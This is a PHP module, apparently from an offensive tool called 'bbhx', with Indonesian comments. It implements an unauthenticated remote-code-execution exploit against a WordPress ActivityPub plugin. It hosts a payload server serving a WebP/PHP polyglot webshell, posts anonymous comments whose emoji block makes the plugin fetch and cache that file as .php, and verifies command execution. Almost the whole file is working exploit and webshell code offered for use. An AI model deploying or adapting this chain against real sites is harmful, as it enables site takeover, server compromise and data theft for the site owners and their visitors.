<?php
/**
 * bbhx — mod-activitypub
 * Modul unauth: ActivityPub (CVE-2026-131965) — file .php lewat komentar block emoji -> remote media cache.
 *
 * Alur (semua tanpa login):
 *   1. bbhx nyalain payload server kecil (php -S + router generated) yang serve "WebP 1x1 valid
 *      + shell PHP ditempel di ekor" di path /p/<n>. Response header-nya:
 *        Content-Type: image/webp
 *        Content-Disposition: attachment; filename=<n karakter 'a'>.php
 *   2. POST komentar anonymous berisi block `wp:activitypub/emoji {"url":"<payload>"}` ke post mana
 *      yang komentarnya open -> WP redirect ke moderation-preview URL -> komentar ke-render:
 *      comment_text -> Activitypub\Comment::render_blocks() -> render_block() -> render_emoji_block().
 *      (render_blocks jalan di priority 5, SEBELUM kses walker priority 40 yang nge-strip tag komentar
 *      pending buat anonim — jadi download tetep ke-trigger walau img-nya ke-strip dari HTML.)
 *   3. render_emoji_block naroh URL ke filter `activitypub_remote_media_url` (context 'emoji')
 *      -> Activitypub\Cache\Emoji::import() -> get_or_cache() -> cache():
 *      a. download_url() core nge-rename temp file ngikut filename Content-Disposition
 *         -> file jadi <n a's>.php.
 *      b. validate_mime_type(): finfo (image/webp), getimagesize(), file_is_displayable_image(),
 *         wp_check_filetype_and_ext() SEMUA lolos. Method 4 (rename ke ekstensi mime yang diharapkan)
 *         GAGAL: <n a's>.php -> <n a's>.webp = n+5 karakter (n=251 -> 256) > limit 255 ->
 *         move false, copy fallback false -> path nyangkut dengan ekstensi .php.
 *      c. optimize_image(): image editor BISA load webp-nya, tapi save ke <n a's>.webp (256 karakter)
 *         juga gagal -> WP_Error "Image Editor Save Failed" -> balikin file apa adanya (.php tetep).
 *      d. cache() nyimpan jadi <md5(url path)>.php di wp-content/uploads/activitypub/emoji/<host>/.
 *   4. File .php itu = webshell polyglot (byte RIFF...WEBP di depan + <?php ... ?> di ekor)
 *      -> verifikasi ?bbhx=echo BBHX_OK -> shell dapet.
 *
 * Ladder n (panjang nama file): 251 = pas limit komponen 255 (.php = 255 lolos, .webp = 256 gagal) —
 * Linux/macOS/Docker + Windows yang toleran long path; 222 = Windows MAX_PATH 260 + tempdir 33 karakter
 * (C:\Users\<u>\AppData\Local\Temp): .php = 260 lolos, .webp = 261 gagal; 200/150/100/50/25/10 =
 * tempdir panjang (n = 255 - len(tempdir)). Rung yang mendarat .webp/.jpg => rename gak gagal => rung lain.
 * Comment flood = 15 detik (wp_throttle_comment_flood) -> sleep 16 detik antar rung.
 *
 * Syarat: plugin activitypub AKTIF <= 9.4.3 (9.4.4 nambal: OUTPUT_FORMATS cuma jpg/png), post yang
 * komentarnya open, dan target bisa nge-reach payload server bbhx (localhost/lab/LAN — target remote
 * di balik NAT: pakai --ap-url ke server yang serve payload sama, atau taro bbhx di mesin yg bisa dijangkau).
 * Port server: 8080 atau 80 (wp_http_validate_url: http_allowed_safe_ports = 80/443/8080 + port site).
 *
 * Efek samping: 1 komentar per rung (author bbhx-ap<n>-<hex>) nempel di post; file cache
 * uploads/activitypub/emoji/<host>/<md5>.php; router+log di temp dir. Bersihin: hapus file cache +
 * komentar (wp comment delete <id> --force) + folder emoji/<host> kalau mau kosong.
 */

/** WebP 1x1 valid (VP8 lossy, 68 byte) — base64 biar sisi bbhx gak butuh GD. */
function ap_webp_b64() {
    return 'UklGRjwAAABXRUJQVlA4IDAAAADQAQCdASoBAAEAAUAmJaACdLoB+AADsAD+8ut//NgVzXPv9//S4P0uD9Lg/9KQAAA=';
}

/** Shell PHP buat nempel di ekor polyglot (gaya shell_code() + ob_clean biar prefix webp-nya kebuang). */
function ap_tail_code() {
    return <<<'PHP'
<?php
if (isset($_GET['bbhx']) || isset($_POST['bbhx'])) {
    while (ob_get_level() > 0) { ob_end_clean(); }
    $cmd = isset($_GET['bbhx']) ? $_GET['bbhx'] : $_POST['bbhx'];
    header('Content-Type: text/plain; charset=utf-8');
    $out = null;
    if (function_exists('shell_exec')) { $out = @shell_exec($cmd . ' 2>&1'); }
    if ($out === null && function_exists('exec')) { $o = []; @exec($cmd . ' 2>&1', $o); $out = implode("\n", $o); }
    if ($out === null && function_exists('system')) { ob_start(); @system($cmd . ' 2>&1'); $out = (string) ob_get_clean(); }
    if ($out === null && function_exists('passthru')) { ob_start(); @passthru($cmd . ' 2>&1'); $out = (string) ob_get_clean(); }
    if ($out === null && function_exists('popen')) { $fh = @popen($cmd . ' 2>&1', 'r'); if ($fh) { $out = ''; while (!feof($fh)) { $out .= (string) fread($fh, 4096); } pclose($fh); } }
    if ($out === null || $out === false) $out = '[bbhx] semua exec function disabled';
    echo $out;
    exit;
}
PHP . "\n?>\n";
}

/** Isi polyglot: byte WebP + tail PHP. */
function ap_polyglot() {
    return base64_decode(ap_webp_b64()) . "\n" . ap_tail_code();
}

/** File router buat payload server (php -S). Route /p/<n> -> polyglot + CD filename <n a's>.php. */
function ap_router_file() {
    $tpl = <<<'TPL'
<?php
// bbhx AP payload router (generated) — serve /p/<n>: WebP valid + PHP shell, CD filename <n a's>.php
$path = parse_url($_SERVER['REQUEST_URI'] ?? '/', PHP_URL_PATH);
if (preg_match('#^/p/(\d+)$#', (string) $path, $m)) {
    $n = min(300, max(1, (int) $m[1]));
    $webp = base64_decode('__B64__');
    $tail = __TAIL__;
    header('Content-Type: image/webp');
    header('Content-Disposition: attachment; filename=' . str_repeat('a', $n) . '.php');
    echo $webp . $tail;
    return true;
}
http_response_code(404);
TPL;
    $php = str_replace(
        ['__B64__', '__TAIL__'],
        [ap_webp_b64(), var_export(ap_tail_code(), true)],
        $tpl
    );
    $f = sys_get_temp_dir() . DIRECTORY_SEPARATOR . 'bbhx_ap_router.php';
    file_put_contents($f, $php);
    return $f;
}

/** Ladder panjang nama file (lihat header modul buat rasional per rung). */
function ap_ladder() {
    return [251, 222, 200, 150, 100, 50, 25, 10];
}

/** IP lokal yang bisa dijangkau target: localhost target -> 127.0.0.1; else trik UDP socket; else hostname. */
function ap_local_host($targetHost) {
    $t = strtolower((string) $targetHost);
    if (in_array($t, ['localhost', '127.0.0.1', '::1', '[::1]'], true)) return '127.0.0.1';
    if (function_exists('socket_create')) {
        $s = @socket_create(AF_INET, SOCK_DGRAM, 0);
        if ($s) {
            if (@socket_connect($s, $targetHost, 80)) {
                $name = '';
                $port = 0;
                if (@socket_getsockname($s, $name, $port) && $name !== '' && $name !== '0.0.0.0') {
                    @socket_close($s);
                    return $name;
                }
            }
            @socket_close($s);
        }
    }
    $ip = gethostbyname(gethostname());
    return (is_string($ip) && $ip !== '') ? $ip : '127.0.0.1';
}

/** GET sederhana dari sisi bbhx (buat verifikasi payload server sendiri). Return [code, body]. */
function ap_probe_url($url) {
    $ch = curl_init($url);
    curl_setopt_array($ch, [
        CURLOPT_RETURNTRANSFER => true,
        CURLOPT_FOLLOWLOCATION => true,
        CURLOPT_MAXREDIRS      => 3,
        CURLOPT_TIMEOUT        => 5,
        CURLOPT_CONNECTTIMEOUT => 2,
    ]);
    $b = curl_exec($ch);
    $code = (int) curl_getinfo($ch, CURLINFO_RESPONSE_CODE);
    curl_close($ch);
    return [$code, (string) $b];
}

/** Matikan proc php -S beneran: proc_terminate + (Windows) taskkill /F /T biar gak nyangkut. */
function ap_kill($proc) {
    if (!is_resource($proc)) return;
    $st = @proc_get_status($proc);
    $pid = (int) ($st['pid'] ?? 0);
    // Windows: taskkill /T HARUS sebelum proc_close — kalau parent (cmd) udah mati, anak php -S
    // lepas dari tree & taskkill /T /PID parent gagal -> server orphan nyangkut di port.
    if (PHP_OS_FAMILY === 'Windows' && $pid > 0) {
        @exec('taskkill /F /T /PID ' . $pid . ' 2>nul');
    }
    @proc_terminate($proc);
    @proc_close($proc);
}

/**
 * Nyalain payload server (php -S + router). Coba port 8080 terus 80 (dua-duanya di
 * http_allowed_safe_ports). Bind 0.0.0.0 biar target remote/LAN juga bisa nyampe.
 * Kalau port udah serve payload (orphan run sebelumnya) -> dipake ulang tanpa spawn.
 * Return ['proc'=>...|null, 'port'=>int, 'log'=>file, 'router'=>file] atau null.
 */
function ap_server_start() {
    if (!function_exists('proc_open')) return null;
    // (re)create file router — proses orphan run sebelumnya baca ulang file ini tiap request
    $router = ap_router_file();
    $log = sys_get_temp_dir() . DIRECTORY_SEPARATOR . 'bbhx_ap_server.log';
    @unlink($log);
    foreach ([8080, 80] as $port) {
        // 0) port udah serve payload? -> pakai ulang (gak spawn proses baru)
        list($code, $body) = ap_probe_url('http://127.0.0.1:' . $port . '/p/251');
        if ($code === 200 && starts_with(ltrim($body), 'RIFF')) {
            dbg('ap: port ' . $port . ' udah serve payload (proses lama) -> dipake ulang');
            return ['proc' => null, 'port' => $port, 'log' => $log, 'router' => $router];
        }
        if ($code > 0) {
            // ada server lain yang jawab (mis. WP di 8080) tapi bukan payload -> jangan buang 3 dtk double-bind
            dbg('ap: port ' . $port . ' dijawab server lain (code ' . $code . ') -> skip');
            continue;
        }
        // 1) spawn php -S
        $cmd = escapeshellarg(PHP_BINARY) . ' -S 0.0.0.0:' . $port . ' ' . escapeshellarg($router);
        $pipes = [];
        $proc = @proc_open($cmd, [1 => ['file', $log, 'a'], 2 => ['file', $log, 'a']], $pipes);
        if (!is_resource($proc)) { dbg('ap: proc_open port ' . $port . ' gagal'); continue; }
        // tunggu server hidup (maks ~3 dtk), verifikasi beneran serve payload
        $ok = false;
        for ($i = 0; $i < 30; $i++) {
            usleep(100000);
            list($code, $body) = ap_probe_url('http://127.0.0.1:' . $port . '/p/251');
            if ($code === 200 && starts_with(ltrim($body), 'RIFF')) { $ok = true; break; }
            $status = proc_get_status($proc);
            if (empty($status['running'])) { dbg('ap: php -S port ' . $port . ' mati (bind? cek ' . $log . ')'); break; }
        }
        if ($ok) {
            dbg('ap: payload server nyala di port ' . $port);
            return ['proc' => $proc, 'port' => $port, 'log' => $log, 'router' => $router];
        }
        ap_kill($proc);
        dbg('ap: port ' . $port . ' gagal -> coba berikutnya');
    }
    return null;
}

/** Matikan payload server + hapus file temp-nya. */
function ap_server_stop($srv) {
    if (!is_array($srv)) return;
    if (isset($srv['proc'])) ap_kill($srv['proc']);
    if (!empty($srv['log'])) @unlink($srv['log']);
    if (!empty($srv['router']) && is_file($srv['router'])) @unlink($srv['router']);
}

/** Daftar ID post yang komentarnya open: REST posts/pages dulu, fallback scan halaman (form komentar). */
function ap_find_comment_posts(Http $h, $max = 8) {
    $ids = [];
    foreach (['posts', 'pages'] as $type) {
        foreach (['/?rest_route=/wp/v2/' . $type, '/wp-json/wp/v2/' . $type] as $ep) {
            $sep = has($ep, '?') ? '&' : '?';
            $r = $h->request($h->u($ep . $sep . 'per_page=20&_fields=id,comment_status'));
            if ($r['code'] !== 200) continue;
            $j = json_decode($r['body'], true);
            if (!is_array($j)) continue;
            foreach ($j as $p) {
                if (isset($p['id'], $p['comment_status']) && 'open' === $p['comment_status']) $ids[] = (int) $p['id'];
            }
            break;
        }
        if ($ids) break;
    }
    if (!$ids) {
        foreach (bbhx_page_urls($h, 15) as $u) {
            $r = bbhx_fetch_page($h, $u);
            if ($r['code'] !== 200) continue;
            if ((preg_match('/name=["\']comment_post_ID["\'][^>]*value=["\'](\d+)["\']/i', $r['body'], $m)
                    || preg_match('/value=["\'](\d+)["\'][^>]*name=["\']comment_post_ID["\']/i', $r['body'], $m))) {
                $ids[] = (int) $m[1];
                if (count($ids) >= $max) break;
            }
        }
    }
    return array_slice(array_values(array_unique($ids)), 0, $max);
}

/** POST komentar anonymous berisi block activitypub/emoji. FOLLOWLOCATION on -> body = halaman preview. */
function ap_post_comment(Http $h, $postId, $payloadUrl, $author) {
    $host = parse_url($h->base, PHP_URL_HOST) ?: 'example.com';
    $host = preg_replace('/[^A-Za-z0-9.-]/', '', $host);
    $body = '<!-- wp:activitypub/emoji {"url":"' . $payloadUrl . '"} -->:x:<!-- /wp:activitypub/emoji -->';
    return $h->request($h->u('/wp-comments-post.php'), http_build_query([
        'author'          => $author,
        'email'           => $author . '@' . $host,
        'url'             => '',
        'comment'         => $body,
        'comment_post_ID' => $postId,
        'comment_parent'  => '0',
        'submit'          => 'Post Comment',
    ]));
}

/**
 * URL kandidat file cache: uploads/activitypub/emoji/<host payload>/<md5(path)>.<ext>.
 * Host = wp_parse_url(payload, PHP_URL_HOST); hash = md5(URL path) (Emoji::generate_hash()).
 */
function ap_expected_urls($uploadsUrl, $payloadUrl) {
    $host = (string) parse_url($payloadUrl, PHP_URL_HOST);
    $path = (string) parse_url($payloadUrl, PHP_URL_PATH);
    $hash = md5($path);
    $dir = rtrim((string) $uploadsUrl, '/') . '/activitypub/emoji/' . $host;
    $urls = [];
    foreach (['php', 'webp', 'jpg', 'jpeg', 'png', 'gif'] as $ext) {
        $urls[$ext] = $dir . '/' . $hash . '.' . $ext;
    }
    return $urls;
}

/** Ekstrak URL cached dari <img class="emoji"> di HTML (kalau kses gak ke-strip). Return '' klo gak ada. */
function ap_parse_cached_img($html, $remoteUrl) {
    if (!preg_match_all('/<img\b[^>]*>/i', (string) $html, $m)) return '';
    foreach ($m[0] as $img) {
        if (!preg_match('/class=["\']emoji["\']/i', $img)) continue;
        if (!preg_match('/\bsrc=["\']([^"\']+)["\']/i', $img, $sm)) continue;
        $src = html_entity_decode($sm[1], ENT_QUOTES, 'UTF-8');
        if ($src !== '' && $src !== $remoteUrl) return $src; // != remote -> pasti cached
    }
    return '';
}

/**
 * Modul unauth ActivityPub <= 9.4.3 (CVE-2026-131965).
 * Return URL shell (polyglot .php) atau null.
 *
 * @param array       $opts        opsi CLI (ap_url = base payload server manual).
 * @param string      $uploadsUrl  baseurl uploads (buat URL kandidat; bisa salah kalau di-alias).
 * @param bool        $knownPatched versi > 9.4.3 -> warning + skip.
 * @param string|null $version     versi terdeteksi (buat catatan < 8.0.0).
 */
function try_activitypub(Http $h, array $opts, $uploadsUrl, $knownPatched = false, $version = null) {
    if ($knownPatched) {
        warn('activitypub v' . $version . ' terdeteksi -> udah ditambal (butuh <= 9.4.3; '
            . '9.4.4+ cache cuma nyimpan jpg/png — OUTPUT_FORMATS)');
        return null;
    }
    if ($version !== null && version_compare($version, '8.0.0', '<')) {
        dim('catatan: activitypub ' . $version . ' < 8.0.0 (di luar rentang CVE-2026-131965; '
            . 'remote cache udah ada sejak 5.6.0 — tetep dicoba, jujur aja kalau gak kena)');
    }

    // ---- payload base URL: --ap-url manual, ato server sendiri
    $base = rtrim(trim((string) ($opts['ap_url'] ?? '')), '/');
    $srv = null;
    $port = null;
    if ($base !== '') {
        list($code, $body) = ap_probe_url($base . '/p/251');
        if ($code !== 200 || !starts_with(ltrim($body), 'RIFF')) {
            warn('--ap-url: ' . $base . '/p/251 gak serve payload webp (code ' . $code . ') — tetap dicoba');
        }
        info('payload server manual: ' . $base . '/p/<n>');
    } else {
        $th = (string) parse_url($h->base, PHP_URL_HOST);
        $host = ap_local_host($th);
        $srv = ap_server_start();
        if (!$srv) {
            warn('payload server gak bisa nyala (port 8080 & 80 sibuk?) — coba --ap-url ke server yang serve payload sama');
            return null;
        }
        $port = $srv['port'];
        $base = 'http://' . $host . ($port === 80 ? '' : ':' . $port);
        info('payload server bbhx: ' . $base . '/p/<n> (host payload buat direktori cache: ' . $host . ')');
        if ($host !== '127.0.0.1' && $host !== $th) {
            dim('host payload = IP lokal ' . $host . ' (rute ke target). Kalau target gak bisa nyampe -> '
                . 'jalanin bbhx di mesin yang sama / pakai --ap-url');
        }
    }

    // ---- post yang komentarnya open
    $posts = ap_find_comment_posts($h);
    if (!$posts) {
        warn('post yg komentarnya open gak ketemu (REST posts/pages + scan halaman form komentar)');
        ap_server_stop($srv);
        return null;
    }
    dbg('ap: kandidat post comment-open: ' . implode(',', $posts));

    $ladder = ap_ladder();
    $comments = 0;
    $lastResult = '';
    foreach ($ladder as $i => $n) {
        $url = $base . '/p/' . $n;
        $exp = ap_expected_urls($uploadsUrl, $url);
        if ($i > 0) {
            info('rung n=' . $n . ' (' . $lastResult . ' -> rename gak gagal di FS target; coba nama lebih pendek)');
            sleep(16); // comment flood 15 detik (wp_throttle_comment_flood)
        }

        $posted = false;
        foreach (array_slice($posts, 0, 2) as $postId) {
            $author = 'bbhx-ap' . $n . '-' . bin2hex(random_bytes(3));
            $r = ap_post_comment($h, $postId, $url, $author);
            $comments++;
            if ($r['code'] === 429) { // flood
                sleep(16);
                $r = ap_post_comment($h, $postId, $url, $author);
            }
            if ($r['code'] !== 200 && $r['code'] !== 302) {
                dbg('ap: post comment ke post ' . $postId . ' code=' . $r['code'] . ' (' . ($r['error'] ?? '') . ')');
                continue;
            }
            $posted = true;
            // Render terjadi selama FOLLOWLOCATION (moderation-preview) -> cache ke-trigger.
            // 1) URL deterministik (uploads guess)
            if (verify_shell($h, $exp['php'])) {
                ok('activitypub: shell ke-cache sbg .php -> ' . $exp['php']);
                dim('rung n=' . $n . ' (nama CD ' . ($n + 4) . ' karakter; rename .webp ' . ($n + 5) . ' gagal -> ekstensi .php nyangkut)');
                record('activitypub', [
                    'payload'  => $url,
                    'port'     => $port,
                    'rung'     => $n,
                    'shell'    => $exp['php'],
                    'comments' => $comments,
                    'cached'   => $exp['php'],
                ]);
                ap_server_stop($srv);
                return $exp['php'];
            }
            // 2) img class="emoji" di preview (kalau gak ke-strip kses) — anti-alias uploads
            $cachedImg = ap_parse_cached_img($r['body'], $url);
            if ($cachedImg !== '') {
                $full = $h->abs($cachedImg);
                if (verify_shell($h, $full)) {
                    ok('activitypub: shell ketemu dari img emoji (uploads alias) -> ' . $full);
                    record('activitypub', ['payload' => $url, 'port' => $port, 'rung' => $n, 'shell' => $full, 'comments' => $comments, 'cached' => $full]);
                    ap_server_stop($srv);
                    return $full;
                }
            }
            // 3) ekstensi lain yang mendarat?
            $landed = '';
            foreach (['webp', 'jpg', 'jpeg', 'png', 'gif'] as $e) {
                $r2 = $h->request($exp[$e]);
                if ($r2['code'] === 200) { $landed = $e; break; }
            }
            if ($landed !== '') {
                $lastResult = 'rung n=' . $n . ' mendarat .' . $landed;
                info($lastResult . ' (target gak gagalin rename .webp -> perlu nama lain)');
                break; // coba rung berikutnya (post yang sama udah kepakai)
            }
            $lastResult = 'rung n=' . $n . ': file gak ketemu';
            dbg($lastResult . ' (payload ke-fetch? validasi mime? FS? — cek ' . ($srv['log'] ?? 'server manual') . ')');
            break; // satu post cukup per rung; kalau gagal ya rung lain
        }
        if (!$posted) {
            warn('rung n=' . $n . ': komentar gak ke-post di post mana pun (comments closed? duplikat?)');
            break;
        }
    }

    warn('activitypub: semua rung gagal — file .php gak mendarat. Kemungkinan: payload server gak ke-reach '
        . 'target (pakai --ap-url), validasi mime nolak, FS target beda perilaku rename, atau plugin '
        . 'gak aktif (readme.txt kebaca tapi plugin nonaktif -> block gak ke-render)');
    record('activitypub', ['payload' => $base . '/p/<n>', 'port' => $port, 'comments' => $comments, 'shell' => null, 'last' => $lastResult]);
    ap_server_stop($srv);
    return null;
}
